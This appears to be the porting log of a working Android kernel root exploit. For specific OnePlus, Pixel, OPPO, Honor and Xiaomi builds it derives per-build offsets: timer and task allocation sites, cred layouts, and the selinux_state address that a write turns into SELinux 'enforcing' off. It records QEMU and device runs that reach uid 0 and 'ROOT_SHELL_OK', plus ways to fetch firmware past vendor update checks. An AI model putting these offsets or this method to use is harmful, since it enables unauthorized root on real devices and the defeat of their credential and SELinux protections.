This is a **new kernel binary**, not a sibling of any Xiaomi 6.6.118 payload,
even though every derived constant happens to coincide with the kunzite/mist
pair (only the release string differs in the conf). The image is the same
36 801 024-byte size as kunzite/mist but 8 737 of its 8 984 4K pages differ,
and its banner `-gc4127a25dcf3-ab15863337` matches no existing profile. Every
constant below was nevertheless derived independently from this `Image`
(disassembly + BTF + embedded `ikconfig`), not copied from the Xiaomi confs.

- **F1** VULNERABLE, same ordering as the other 6.6 builds:
  `exec_mmap` (`0xffffffc0803d51cc`) -> `exec_task_namespaces`
  (`0xffffffc0803d51fc`) -> **`posix_cpu_timers_exit`**
  (`0xffffffc0803d5214`) -> `exit_itimers` (`0xffffffc0803d5224`).
  Embedded `ikconfig` confirms `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_ARM64_4K_PAGES=y` (16K not set), `CONFIG_SLUB=y`.
- **F2** `init_posix_timers` (`0xffffffc081d18c20`) creates
  `posix_timers_cache` with `mov w1, #0x108` and flags `0x4040000`
  (`SLAB_PANIC|SLAB_ACCOUNT`), storing the cache at
  `0xffffffc08234c760`. `do_timer_create` (`0xffffffc080195ca0`) loads it
  with `adrp x20, 0xffffffc08234c000` + `ldr x0, [x20, #0x760]` and calls
  `bl kmem_cache_alloc` at `0xffffffc080195d44` ->
  **`timer_site = 0xffffffc080195d48`** (`low21 0x195d48`).
  (`mov w1, #0xdc0` there is `GFP_KERNEL|__GFP_ZERO`, not a size — the size
  comes from the cache). `copy_process` (`0xffffffc0800ab7fc`) allocates
  `task_struct_cachep` (`0xffffffc082325990`) through
  `kmem_cache_alloc_node` at `0xffffffc0800ab938` (`mov w1, #0xcc0` is
  `GFP_KERNEL`) ->
  **`copy_process_low21 = 0xab93c`** (identical to the four Xiaomi 6.6.118
  builds, as expected — that call site does not move with the vendor
  defconfig here). `dup_task_struct` is inlined.
- **F3** BTF layout (same as the 6.6 family): `cred` `0xb8` with
  `usage 0x0` (8 bytes), `uid 0x8`, `gid 0xc`, `suid 0x10`, `sgid 0x14`,
  `euid 0x18`, `egid 0x1c`, `fsuid 0x20`, `fsgid 0x24`, `securebits 0x28`,
  `cap_inheritable 0x30`, `cap_permitted 0x38`, `cap_effective 0x40`,
  `cap_bset 0x48`, `cap_ambient 0x50`, `security 0x80`, `user 0x88`,
  `user_ns 0x90`, `ucounts 0x98`, `group_info 0xa0`;
  `task_struct` `0x12c0` with `real_cred 0x818`, `cred 0x820`;
  `k_itimer` `0x108` with `it 0x78` (`rcu 0xf8`).
- **F4** `cred_init` (`0xffffffc081d12358`) `mov w1, #0xb8` with flags
  `0x2000` (`SLAB_HWCACHE_ALIGN`) plus `movk w3, #0x404, lsl #16`
  (`SLAB_PANIC|SLAB_ACCOUNT`) -> `0x4042000` -> `cred_req 0xb8`,
  `cred_alloc 0xc0`.
  `task_struct_vendor_size_setup` (`0xffffffc081d0041c`) is present and adds
  the parsed value to `mov w9, #0x12c0`, capped at `0x400`; this image's
  vendor_boot bootconfig and `dtb` carry **no**
  `android_arch_task_struct_size=` parameter, so `task_alloc_bytes = 0x12c0`
  (confirmed at runtime: `task_struct` slabinfo object is 4800 = `0x12c0`).
  `alloc_req_off = 0x10` (`trace_event_raw_kmem_cache_alloc`:
  `bytes_req` at bit 192, `call_site` at bit 64) — 6.6, no `name` field.
  `timer_node_off = 0x78`.
- **F5** `selinux_state 0xffffffc08236a2e0` (preceded immediately by
  `avc_latest_notif_update.notif_lock` at `0xffffffc08236a2d8`, and BTF puts
  `enforcing` at bit 0, so the `-7` store lands on `enforcing`);
  `panic_on_warn 0xffffffc08211ae0c`, `root_user 0xffffffc08213f1e0`,
  `init_user_ns 0xffffffc08213ef50`, `init_ucounts 0xffffffc082140cb0`,
  `init_groups 0xffffffc082140740`. All 6/6 match the vmlinux
  (`validate_conf.py`).
- **F6** `__start_lsm_info` registers `capability` (order -1),
  `selinux` (order 0, `selinux_blob_sizes.lbs_cred = 24`),
  `bpf` (order 0, `lbs_cred = 0`), `integrity` (order 1). `CONFIG_LSM`
  names `landlock,lockdown,yama,loadpin,safesetid,selinux,smack,tomoyo,apparmor,bpf`
  but the embedded config sets `# CONFIG_SECURITY_LANDLOCK is not set`,
  `# CONFIG_SECURITY_YAMA is not set`, `# CONFIG_SECURITY_LOCKDOWN_LSM is
  not set`, `# CONFIG_SECURITY_SAFESETID is not set`,
  `# CONFIG_SECURITY_SMACK is not set`, `# CONFIG_SECURITY_TOMOYO is not set`
  and `# CONFIG_SECURITY_APPARMOR is not set`, so **selinux is the first
  cred-blob contributor** -> `selinux_blob_off = 0x0`.
  `conf/cve-2026-98260/6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k.conf` passes
  `validate_conf.py` with 0 errors (`do_timer_create` bl ->
  `0xffffffc080195d48`, `copy_process` low21 `0xab93c`, 6/6 symbols,
  `alloc_req_off 0x10`). The worst-case node spills into the designed retry
  path (`slab 0x2000 obj 0x108: worst node=0x1f68 cred_end=0x2038`), the
  same class as the other 6.6 profiles. `--selfcheck` against the real
  factory Image reports `ok (0 failures)` for all ten invariants plus the
  informational spill line (`logs/oneplus13-selfcheck-20261127.log`), and the
  conf gate refuses a foreign banner before any kernel access: booting the
  kunzite/mist Image and handing it this conf prints
  `[-] conf release mismatch: conf=6.6.118-…-gc4127a25dcf3-ab15863337-4k
  running=6.6.118-…-g666ad52b8230-ab15657065-4k`, exit 1
  (`logs/oneplus13-wrongbanner-20261127.log`).
- **F7-F11 / F14 (QEMU)** booted the factory Image in `qemu-system-aarch64
  -M virt` at 4K pages with `slub_min_order=1`, driving the shipped NDK r29
  aarch64 `timer` binary through `mass.py` as uid 2000
  (`runhigh: uid=2000 euid=2000 gid=2000`). **All gates PASS**
  (`logs/mass-oneplus13.json`):
  - `slabinfo`: `posix_timers_cache` obj `0x108` order 1 (31 objects,
    pagesperslab 2), `task_struct` obj `0x12c0` — the profile's
    `timer_alloc` / `slab_order` / `task_alloc_bytes` are the kernel's own.
    Booted a second time without `slub_min_order` and at `smp=8`: the order
    still came out 1, so the geometry is not a harness artifact. A full
    no-hint pass (no `slub_min_order`, no `android_arch_task_struct_size`)
    also reproduces `F9_probe=PASS(recs=4096 kept=4096)` and `F11=PASS`
    (`logs/oneplus13-nohint-{probe,verify}-20261127.log`).
  - F7 `target` mode reports `kernel=6.6.118-…-gc4127a25dcf3-ab15863337-4k`,
    `pagesize=4096`, `timer_site=0xffffffc080195d48`, `protocol=3`; exit 0
    (`logs/oneplus13-f7-target-20261127.log`). The `target=lynx` line in that
    output is a hard-coded legacy marker the binary prints for every profile,
    so the gate was tightened to check `kernel=` / `pagesize=` /
    `timer_site=` instead of it.
  - F8 `page_alloc=275 page_free=273 pairs=1029`.
  - F9 `recs=4096 kept=4096`, `pair agree=1`.
  - F10 `made=512 votes=512` (`[base] … order=1 size=0x2000`).
  - F11 `child report uid=0 euid=2000 setuid(0)=0 errno=0 resuid=0/0/2000`
    + `ROOT_SHELL_OK`, `cred writes landed`. `mass.py` runs F11 twice; both
    gate runs landed the plant on the **first** attempt (`plant attempt 1/6`,
    `logs/…f11-1.log` and `…f11-2.log`). A separate manual verify boot took
    a retry (`[!] plant 1 left child uid=2000; retrying` -> `attempt 2/6`) and
    still reached `resuid=0/0/2000` + `ROOT_SHELL_OK`
    (`logs/oneplus13-f11-verify-20261127.log`); the no-hint boot landed on
    attempt 1 again (`logs/oneplus13-nohint-verify-20261127.log`).
    Transcripts: `logs/mass-oneplus13.json`, plus the four logs above.

  Note on the harness: `runhigh` in the port tree still had only the
  `RLIMIT_NOFILE` raise (no uid drop), and `gate_verify()` still required
  `euid=0` on the report line, which the uid-only plant never prints. Both
  were corrected in `work/qemu/runhigh.c` and `work/qemu/mass.py` for this
  port: `runhigh` now `setresgid`/`setresuid`s to 2000 after raising the fd
  limit (and `init` makes tracefs world-writable so uid 2000 can drive it),
  and `gate_verify()` accepts the `uid=0 euid=2000` wake line, rejects a
  `runhigh: uid=0` root harness outright, and requires `resuid=0/0/…` after
  the child's own `setuid(0)`. `gate_target()` likewise stopped gating on the
  hard-coded `target=lynx` marker and now compares `kernel=`, `pagesize=`
  and `timer_site=` against the conf, so one profile's boot can no longer
  satisfy another profile's F7.

**Runtime gates still pending**: **F12** (`timer permissive`),
**F13** (`timer fake` + KernelSU) need a physical CPH2653 — the hardware run
below exercised the root chain but neither permissive mode nor `fake`.
The **F16** row is in `docs/supported-devices.md` as `tested`.
Port status: static re-derivation (F1-F6), QEMU runtime (F7-F11, F14) and
the device root chain (F15) complete for this build.

### F15 device run (CPH2653, 2026-11-27)

The shipped aarch64 binary (`./timer --conf …`) on the phone, run the normal
way as the shell user:

```
[+] device=OP5D55L1 kernel=6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k
    pagesize=4096 profile=6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k.conf
[ids] page_alloc=275 page_free=273 pairs=1029
[base] made=512 site=0xffffffe9ccd95d48 slide=0x294cc00000 best=0xffffff81e727e000 count=31
[cred] attempt=0 child=798 R=0xffffff8826034600 site_low=0xe4064 task=0xffffff882daf12c0
```

- F7 skew: `site=0xffffffe9ccd95d48` with `slide=0x294cc00000` — KASLR moves
  the runtime image, and `site_low` `0x195d48` is the conf's `timer_site`.
- F8 `275/273/1029` and F9 `pairs=1029` are identical to the QEMU run, so
  trace event ids and the page-pair signal are the same on hardware.
- Plant landed on attempt **1/3** (`slab_own=31`, `pair pfn=0xa4c0a4`
  agreeing with `base`), `burst hit=1 after 8ms`, zombie reaped, writes landed.
- Endgame: `[child] woke uid=0 euid=0`, `setresgid(0)=0`, `setuid(0)=0`,
  `[+] child exit status=0` -> **`resuid=0/0/0`**.

`uid=0 euid=0` here is the real result, not the root-harness artifact the
QEMU section warns about: the binary was started by the shell user (uid 2000)
as `./timer`, so a child already at uid 0 can only come from the cred write.

Two differences from the QEMU profile worth noting for future ports: `[base]`
`count=31` (one slab's worth) rather than the QEMU `512`, and the `best`
address sits in the `0xffffff81…` range instead of `0xffffff7f…`. Both are
KASLR/slide artifacts; the `pair_slab_pfn()` agreement is what validated the
base, and the plant still succeeded on the first attempt.

## Pixel 10a (stallion), CP3A.261005.005 — 6.1.162 device gate (2026-11-28)

Hardware report from the device owner. The phone is on the October build, not
the November `6.1.172` one:

- fingerprint: `google/stallion/stallion:17/CP3A.261005.005/16271449:user/release-keys`;
- kernel: `6.1.162-android14-11-g9dd05ae3a1de-ab16261587`, matching the
  bundled 6.1.162 profile by release (page size was not captured);
- KernelSU Manager `v3.3.1 (32680-5)`, `Custom`: `Working [Jailbreak mode]`,
  `LKM`. The manager showed SELinux `Enforcing` and seccomp `Filter`.

The late-loaded module is active on hardware, so the October `stallion` row in
`docs/supported-devices.md` is `tested` (hardware 2026-11-28). The evidence is
a manager screenshot, not a shell log: it establishes the KSU endgame but adds
no F11 `resuid` line, no F12 permissive result and no 200-run reliability
rate. The November `6.1.172` row stays QEMU-only.

## December 2026 Pixel builds — device gates (2026-12-04)

Two December builds were run on hardware, each on a device that already had a
`tested` row for an earlier monthly:

### Pixel 6a (bluejay), CP4A.261205.008.B2 — 6.1.172 shared

- kernel: `6.1.172-android14-11-g685790ab5382-ab16614533`, built
  `#1 Thu Oct 15 06:03:47 UTC 2026`, matching the shared December 6.1.172
  profile by release. The Pixel 6a is a 4K device and ships no `kernel_16k`,
  so this is the 4K sibling;
- build: `CP4A.261205.008.B2`, Android 17, security patch `2026-12-05`;
- baseband `g5123b-145971-260828-B-…`, the `bluejay` value in its factory
  `android-info.txt`; the other 6.1 devices on this build use different
  baseband strings;
- KernelSU-Next `v3.4.2 (33355-S)`: `Working`, hook `Tracepoint`, a
  `NoMount` metamodule installed, SELinux `Enforcing`, seccomp `Filter`.

### Pixel 10 Pro (blazer), CP4A.261205.008.B3 — 6.12.81 4K

- kernel: `6.12.81-android16-6-ge0dafbce8d5c-ab16588451-4k`, built
  `#1 Tue Oct 13 08:02:15 UTC 2026`, matching the December 6.12.81 4K
  profile (the `-4k` banner also selects it);
- build: `CP4A.261205.008.B3`, Android 17, security patch `2026-12-05`;
- KernelSU-Next `v3.4.2 (33355-S)`: `Working`, hook `Tracepoint`, SELinux
  `Enforcing`, seccomp `Disabled`.

Both are manager screenshots, not shell transcripts: they establish the root
chain and KernelSU late-load on the December builds (F15) but add no
`resuid` line, no F12 permissive result and no reliability rate. The
corresponding rows in `docs/supported-devices.md` are `tested`; the other
devices sharing the same two kernels stay `verified in QEMU`.

## OPPO A6 Pro 5G (CPH2781), ColorOS 17.0.0.100(EX01) — 6.18.21-android17-5-o-ga78682d7ab51-4k

First OPPO A-series port, and the first 6.18.21 kernel outside the Xiaomi 18
line. The device was reported as vulnerable by its owner (Android 17, SDK 37,
security patch `2026-11-01`); this section is the port that proves it.

### Getting the package

OPPO's own update check cannot reach this build. Every region and NV byte
answers the same stale Android 16 package —
`CPH2781_11.C.63_1630_202610131631` (`16.0.5.1300(EX01)`, patch `2026-10-01`,
kernel 5.15.197) — and the `F` letter returns `responseCode 2004`
("artifactV1Result is empty") for all of them, over both the PC
(`component-otapc-{sg,eu,in}`) and phone (`component-ota[-in/-eu].coloros.com`)
endpoints, in every mode. A 26-letter sweep of both NV and model strings found
only the `A` and `C` generations.

The Android 17 build is only indexed by Oxygen Updater, whose device list keys
off the **region-suffixed** product name (`CPH2781IN`, `CPH2781PH`) rather
than the bare model:

    product CPH2781IN, method "Stable (full)"
      CPH2781_11.F.69_2690_202611111618  ->  17.0.0.100(EX01)
      6.82 GB  md5 6898107f211f60bbf37d392f3c37bc2d

`ota.oxygen_updater()` now reads that API and `fetch_boot.py` routes `a6-pro`
through it, so the artifact is reproducible with
`python3 fetch_boot.py fetch a6-pro`. The vendor CDN link it returns carries
its own signature, so `payload.bin` is range-read the normal way; the
`A`-letter 5.15.197 image was downloaded first only as a baseline and is not
the port target (no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`).

### F1 — identify

- `CPH2781` `OP5E1BL1`, Android 17, build `CP2A.260605.016`, security patch
  `2026-11-01`, fingerprint
  `OPPO/CPH2781/OP5E1BL1:17/CP2A.260605.016/V.R4T2.3215ebd-b26cc9-b436c3:user/release-keys`.
- `uname -r` `6.18.21-android17-5-o-ga78682d7ab51-4k`, 4K pages.
- `begin_new_exec` order, from the disassembly:
  `exec_task_namespaces` → **`posix_cpu_timers_exit` at 0xffffffc0804bf03c**
  → `exit_itimers` at `0xffffffc0804bf04c`. **Vulnerable**; the timer cleanup
  still runs under `sighand->siglock` while the `posix_timers_cache` object is
  freed before the itimers are dropped.

### F2 — factory artifacts

| file | sha256 |
|---|---|
| `boot.img` | `ce10f4320b2172f99da447dbe30e1f138039f1974d778c13df9a8d7e45b1d5c9` |
| `init_boot.img` | `7cfd9e0479bd09393a54db80193a6cbb8bd18e95beaece143973172b39b36ecc` |
| `vendor_boot.img` | `862f7d910fe5395f98756f11304bc88f8205b07a3eb8359798c4b1f1deebf1fa` |
| `dtbo.img` | `9063ac09d356d90ac7689586e970d4b95fb5b732a48ad3f8c6d9922f5e56c4d5` |

- `boot.img` header v4, kernel member LZ4-legacy (`02 21 4c 18`), 20 543 755
  bytes → `lz4 -dc` → raw `Image`
  `146bcdda39829d139cb954336b7ac9351821253ce40347e1f0eb5b81dbb448a4`
  (43 461 120 bytes), banner
  `Linux version 6.18.21-android17-5-o-ga78682d7ab51-4k (kleaf@build-host)`,
  built with clang 22.0.1 `+pgo +bolt +lto +mlgo`.
- `vmlinux-to-elf` recovered 158 651 symbols from `kallsyms`; carved `.BTF`
  6 998 628 bytes at `0x1b8b000`, 11 663 structs.
- Embedded `IKCFG_ST` config at 20 443 616: `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_SECURITY_LANDLOCK=y`, `CONFIG_SLUB=y`, `CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y`,
  `CONFIG_INIT_ON_FREE_DEFAULT_ON` unset, `CONFIG_SLAB_FREELIST_HARDENED=y`,
  `CONFIG_DEBUG_INFO_BTF=y`, `CONFIG_PREEMPT=y`.
- `vendor_boot` cmdline sets `android_arch_task_struct_size=512`.

### F3 — the two call sites

`posix_timers_cache` is `static __ro_after_init`, and this LTO build folds the
name into the anonymous `__timer_data.2` kallsyms slot at
`0xffffffc081a6b230`, so a name lookup alone fails. `posixtimer_init` is its
only writer:

    bl   __kmem_cache_create_args          ; size 0x180, align 0x40
    adrp x9, 0xffffffc081a6b000
    str  x0, [x9, #0x230]                  ; posix_timers_cache = cache

`derive_conf.py` now replays that store when the symbol is missing, instead of
refusing the profile (`find_posix_timers_cache`).

- `do_timer_create`: `bl kmem_cache_alloc_noprof` at `0xffffffc08021116c`
  → **`timer_site = 0xffffffc080211170`**. The second site at
  `0xffffffc080211528` brackets the call with `str x8, [x24,#0x50]` /
  `str x21, [x24,#0x50]` around `current->alloc_tag`, so it is the profiling
  path.
- `dup_task_struct`: `bl kmem_cache_alloc_node_noprof` at
  `0xffffffc0800f4c0c` → **`copy_process_low21 = 0xf4c10`** (x0 from
  `task_struct_cachep` at `0xffffffc082987de8`).

### F4 — cred / task geometry

- BTF: `cred` `0xb8` (`usage` 8B, uid `0x8`, euid `0x18`, caps `0x30`,
  security `0x80`, user `0x88`, user_ns `0x90`, ucounts `0x98`,
  group_info `0xa0`); `task_struct` `0x1280` with `cred` at `0x908`;
  `k_itimer` `0x180` with `it` at `0xe0`.
- `cred_init` `mov w1,#0xb8` → `cred_req = cred_size = 0xb8`,
  `cred_alloc = 0xc0`.
- `task_alloc_bytes = 0x1280 + 0x200 = 0x1480` (vendor extension 512 from
  `vendor_boot`). QEMU confirmed it: slabinfo reported `task_struct`
  object `0x1480`, no rounding, because the requested size is already
  `64`-byte aligned.
- `alloc_req_off = 0x18` (6.18 `__data_loc name` in
  `trace_event_raw_kmem_cache_alloc`, size `0x40`).

### F5 — symbols

`selinux_state 0xffffffc0829d8658`, `panic_on_warn 0xffffffc08272bf10`,
`root_user 0xffffffc082751488`, `init_user_ns 0xffffffc0827511d8`,
`init_ucounts 0xffffffc082753008`, `init_groups 0xffffffc082752b48`.

`selinux_state` starts immediately after
`avc_latest_notif_update.notif_lock` (`0xffffffc0829d8650`), so the `-7` store
lands on `enforcing`; BTF puts `enforcing` at bit 0.

`selinux_blob_off = 0x10`, and this build is the first OPPO where the LSM blob
order had to be replayed rather than assumed: `CONFIG_SECURITY_LANDLOCK=y`,
`landlock_cred_security` is `0xb`, so selinux lands at `ALIGN(11, 8) = 0x10`.
Confirmed two ways — `landlock_blob_sizes.lbs_cred` reads `0xb` in the image
and `selinux_blob_sizes.lbs_cred` reads `0x18` (= `0x10 + 8`), while
`selinux_cred_getlsmprop` does `cred->security + lbs_cred` then `+4` for the
dir field.

### F6 — profile

`validate_conf.py` 0 errors: both `do_timer_create` alloc sites resolved, the
6 link-time symbols match the vmlinux, `alloc_req_off` matches BTF.
`--selfcheck` 0 failures, worst-case object `node 0x1ee0 + cred end 0x1fb0`
inside `0x2000` — fits, no spill, so no retry. Wrong banner refused with
`conf release mismatch` before any kernel access. `tools/selftest/run.sh`
passes and reads the new profile's `# Device:` label.

### F7–F11 — QEMU against the factory Image

| gate | result |
|---|---|
| slabinfo | pass — `posix_timers_cache` obj `0x180`, order 1, 21 objects; `task_struct` obj `0x1480`, order 3 |
| F7 `target` | pass |
| F8 `ids` | pass (`a=320 f=318 n=1031`) |
| F9 `probe` | pass (`recs=4096 kept=4096`) |
| F10 `leak` | pass (512/512 votes) |
| F11 `verify` | pass (`resuid=0/0/2000`, first attempt) |

`logs/mass.json` holds the run. F12–F16 still need hardware.

### Porting notes this build added

Two things generalize and are now in `docs/porting.md`:

- **A missing `posix_timers_cache` is not a missing primitive.** LTO builds
  that keep the variable `__ro_after_init` can drop its name from `kallsyms`
  and leave an anonymous `__timer_data.N` slot; recover the address from the
  `str` that follows `__kmem_cache_create_args` in `posixtimer_init` instead of
  concluding the kernel is unportable.
- **OPPO's update check is not authoritative for A-series.** When the vendor's
  `update/v3` answers the same older letter for every region and NV, seek the
  region-suffixed product name in Oxygen Updater; it hands back the signed CDN
  link the vendor service will not.

## HONOR MagicPad 4 (YLE-W09), MagicOS 11.0.0.105(C431E10R103P1H2) — 6.12.58-android16-6-g09eda8c8505a-ab15950084-4k

First Honor port, and the first 6.12.58 kernel outside OPPO. The tablet was
named only by build string; nothing about the vendor's tooling was assumed, and
the package turned out not to need its attestation-gated check API at all.

### Getting the package

Honor publishes no browsable index, but the CDN is anonymous:

    http://update.hihonorcdn.com/TDS/data/bl/files/v{id}/f1/full/filelist.xml

An id is one *package*, so a full build is three of them. The build string is
the key, not a version number:

    11.0.0.105(C431E10R103P1H2)
      base     YLE-LGRP12-OVS 11.0.0.105            v927915  (6.63 GB)
      cust     YLE-W09-CUST 11.0.0.10(C431)         v914260
      preload  YLE-W09-PRELOAD 11.0.0.1(C431R103)   v914261

Only the base zip has a `payload.bin`/kernel. `VERSION.mbn` inside each zip is
the build string, so a candidate id can be classified without downloading it;
`timerroot-port/honor/honor.py` (`list`/`find`/`sweep`/`probe`/`fetch`) does
the sweep and the fetch, and writes the four partitions plus `Image`, `btf.bin`
and `kernel_config`.

The `blversion/v1/version/check` API is **not** a catalogue. It only answers the
next hop for a device's current component versions, and for this build it
demands HnPKI (`keyAttestation` + `deviceCertificate` from `oeminfo`) and
returns `101003731` without it; with plausible but unattested fields it answers
`101003404` ("ota packageInfo is not exist") for every model/version
permutation tried, including `YLE-W09`, `YLE-W00`, `BRP-N21M` and `MBH-N49`.
A miss there proves nothing. The CDN is the source of truth.

### F1 — identify

- Model `YLE-W09` (global/EEA `C431`); the China sibling `YLE-W00` (`C00`) is
  the same `YLE` board on a different kernel branch and is not the port target.
- `uname -r` `6.12.58-android16-6-g09eda8c8505a-ab15950084-4k`, 4K pages.
- `begin_new_exec` order, from the disassembly:
  `exec_task_namespaces` → **`posix_cpu_timers_exit` at 0xffffffc0806c5594**
  → `exit_itimers` at `0xffffffc0806c55a4`. **Vulnerable**; the 6.12.112
  reordering is not backported here.

### F2 — factory artifacts

| file | sha256 |
|---|---|
| `boot.img` | `c1c8f0204f925354bfadfcb2493ac7743aeb94d06559df7090973075a54230e6` |
| `init_boot.img` | `87047e57f2f7c6f14f781d36ff218ebef9bc56acbe453ba92772939fdd3055db` |
| `vendor_boot.img` | `f57213e8952b868529cde45b5504ef0fa83109d382dfe5c72c002738a2832565` |
| `dtbo.img` | `40b99274d29cfb509067f789e9f235a15202ccfb331480db62b5571ea77b3c22` |

- `boot.img` header v4 and the kernel member is **uncompressed**, so the raw
  `Image` is 41 306 624 bytes
  (`fe3ef36476044dcbdb0f281143793199edbbd75acd1d0fa401f35d99005bda6c`),
  banner `Linux version 6.12.58-android16-6-g09eda8c8505a-ab15950084-4k
  (kleaf@build-host)`, clang 19.0.1 `+pgo +bolt +lto +mlgo`.
- `vmlinux-to-elf` recovered 124 253 symbols; carved `.BTF` 6 915 041 bytes at
  `0x19ea3e4`, 10 996 structs.
- Embedded `IKCFG_ST` config: `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_ARM64_4K_PAGES=y`, `CONFIG_SLUB=y`, `CONFIG_SLAB_FREELIST_HARDENED=y`,
  `CONFIG_SLAB_BUCKETS=y`, `CONFIG_DEBUG_INFO_BTF=y`, `CONFIG_PREEMPT=y`,
  `CONFIG_SECURITY_LANDLOCK=y`, `CONFIG_ARM64_VA_BITS=39`.
- `vendor_boot` sets `android_arch_task_struct_size=512` — in the **dtb**, not
  the bootconfig text (14 occurrences, one per DT node), so a `strings` scan of
  the 306-byte `bootconfig` file alone misses it.

### F3 — the two call sites

`posix_timers_cache` survives in `kallsyms` here (unlike the LTO OPPO build),
and `init_posix_timers` is its only writer:

    bl   __kmem_cache_create_args    ; w1 = 0x100, w3 = 0x2100
    str  x0, [x8, #0x4f0]            ; posix_timers_cache = cache
                                     ; 0xffffffc08279d4f0

- `do_timer_create`: `bl kmem_cache_alloc_noprof` at `0xffffffc080517740`
  → **`timer_site = 0xffffffc080517744`**. The twin at
  `0xffffffc080517c20` loads `current->alloc_tag` (`[x20,#0x50]`) around the
  call, so it is the profiling path.
- `copy_process`: `bl kmem_cache_alloc_node_noprof` at `0xffffffc0801d743c`
  → **`copy_process_low21 = 0x1d7440`**, with `x0` loaded from
  `task_struct_cachep` at `0xffffffc0827747b8`.

### F4 — cred / task geometry

| constant | value | source |
|---|---|---|
| `timer_alloc` | `0x100` | `init_posix_timers` `mov w1, #0x100`; BTF `k_itimer` 0x100 |
| `timer_node_off` | `0x78` | BTF `k_itimer.it` (+0x78) → `cpu_timer.node` (+0) |
| `cred_req` | `0xb8` | BTF `cred` 0xb8 and `cred_init` `mov w1, #0xb8` |
| `cred_alloc` | `0xc0` | `SLAB_HWCACHE_ALIGN` on a 0xb8 request |
| `task_cred_off` | `0x900` | BTF `task_struct.cred` |
| `task_alloc_bytes` | `0x1640` | BTF 0x1440 + dtb `android_arch_task_struct_size=512` |
| `alloc_req_off` | `0x10` | BTF `trace_event_raw_kmem_cache_alloc`: `call_site` +0x8, `bytes_req` +0x18 |
| `fullcap` | `0x1ffffffffff` | `cap_last_cap = 0x28` read from the image |

`selinux_blob_off = 0x8`. The runtime `CONFIG_LSM` is
`landlock,lockdown,yama,loadpin,safesetid,selinux,smack,tomoyo,apparmor,ipe,bpf`,
and the static initialisers agree with that order:
`landlock_blob_sizes.lbs_cred = 0x8` (`sizeof(landlock_cred_security)`),
`selinux_blob_sizes.lbs_cred = 0x18` (`sizeof(task_security_struct)`), so
landlock occupies `[0x0,0x8)` and SELinux `[0x8,0x20)`. `lsm_set_blob_sizes`
was read as well: it aligns the running total up to 8 and stores back into each
contributor's `lbs_cred`.

### F5 — symbols

`selinux_state 0xffffffc0827c69a0`, `panic_on_warn 0xffffffc08252afe0`,
`root_user 0xffffffc082552370`, `init_user_ns 0xffffffc0825520f8`,
`init_ucounts 0xffffffc082553d08`, `init_groups 0xffffffc082553838`.

The `selinux_state` static is `0xffffffc0827c69a0`, the `-7` store lands on
`enforcing` at bit 0 (BTF `selinux_state.enforcing` offset 0x0), and the
in-image initialiser reads `enforcing=1`. `panic_on_warn` reads `0` and
`root_user.usage` reads `1`, both as static initialisers should.

### F6 — profile

`conf/cve-2026-98260/6.12.58-android16-6-g09eda8c8505a-ab15950084-4k.conf` is the profile.
`--selfcheck` reports 0 failures in QEMU against the real Image, and reports the
worst case honestly: last object `node 0x1f78`, cred end `0x2048` against a
`0x2000` slab, so it spills on the final object and `run_plant` retries. That is
the same shape as every other 4K/order-1 profile and is expected, not a defect.

`slab_order = 1` is the static 4K guess; it is confirmed, not assumed. The
vendor dtb describes eight CPU nodes, and booting the factory `Image` in QEMU
with eight vCPUs and **no** `slub_min_order` hint made SLUB itself choose an
order-1 `posix_timers_cache` (32 objects, 2 pages), not order 0 — which is what
a 4-vCPU run of the same Image picks. `mass.py` normally pins the order with
`slub_min_order=<conf slab_order>` so the VM reproduces the phone; that pin is
why the sweep log shows order 1, so the unpinned 8-vCPU run is the evidence
that the conf's number is the one this kernel derives on its own. F15 is still
the authoritative check for a device whose online CPU count differs.

### F7–F11 — QEMU against the factory Image

| gate | result |
|---|---|
| slabinfo | pass — `posix_timers_cache` obj `0x100`, order 1, 32 objects (also reproduced without any `slub_min_order` hint at 8 vCPUs); `task_struct` obj `0x1640`, order 3, no rounding |
| F7 `target` | pass |
| F8 `ids` | pass (`a=330 f=328 n=1029`) |
| F9 `probe` | pass (`recs=4096 kept=4096`) |
| F10 `leak` | pass (512/512 votes) |
| F11 `verify` | pass (`resuid=0/0/2000`, first attempt) |

`logs/mp4.json` and `logs/6.12.58-android16-6-g09eda8c8505a-ab15950084-4k.*.log`
hold the run. F12–F16 still need hardware.

### Porting notes this build added

- **An uncompressed kernel member is the easy case.** Honor's header v4
  `boot.img` stores `Image` as-is, so `unpack_bootimg` → `Image` → carve `.BTF`
  works without LZ4 or a vmlinux round-trip. Check `unpack_bootimg`'s
  `kernel_size`/`header version` output before reaching for a decompressor.
- **`android_arch_task_struct_size` can live only in the dtb.** The bootconfig
  text is small and, on this build, does not carry the key; the dtb trailer
  does, once per DT node. Scan the whole `dtb`, not the `bootconfig` file.

---

## Batch port — the 22 newest Xiaomi/Redmi/POCO builds without a profile

`timerroot-port/latest-boot-images/` holds the newest factory `boot.img` for
every code point in `timerroot-port/planned-port-devices.md` (70 kept, 4 twins
hardlinked, 11 dropped below kernel 6.1). Cross-checking those banners against
`conf/` left 22 devices with no profile for the kernel they actually run, in
ten distinct payloads. All ten are now ported; the other 48 devices in that
set already matched an existing profile exactly.

### The ten payloads

| release | devices | kernel sha256 (16) | `timer_site` | `copy_process_low21` |
|---|---|---|---|---|
| `6.1.157-…-g14047afecd8b-ab16012876` | chenfeng, flourite, houji, manet, peridot, ruyi, shennong, zorn | `9d6df641a20f79b8` | `0xffffffc008192b38` | `0xab948` |
| `6.1.157-…-g22bc711aead3-ab15897457` | malachite, warm | `e213b757e560b656` | `0xffffffc008192ba4` | `0xab948` |
| `6.1.157-…-g78a0a76cd7b7-ab15497637` | amethyst, spring | `ac1b05ffb5cdb75d` | `0xffffffc008193300` | `0xac148` |
| `6.1.157-…-gb3d4cdadf339-ab16160610` | lapis | `64f44a29f1c0e52d` | `0xffffffc008192b38` | `0xab948` |
| `6.1.162-…-gddab21e1a7ae-ab16416853` | degas, duchamp, rothko | `e856f5d343ffb00b` | `0xffffffc008192860` | `0xab868` |
| `6.6.30-…-g6b55ce738535-4k` | gale | `a1920914846e64d5` | `0xffffffc0801885ec` | `0xaa19c` |
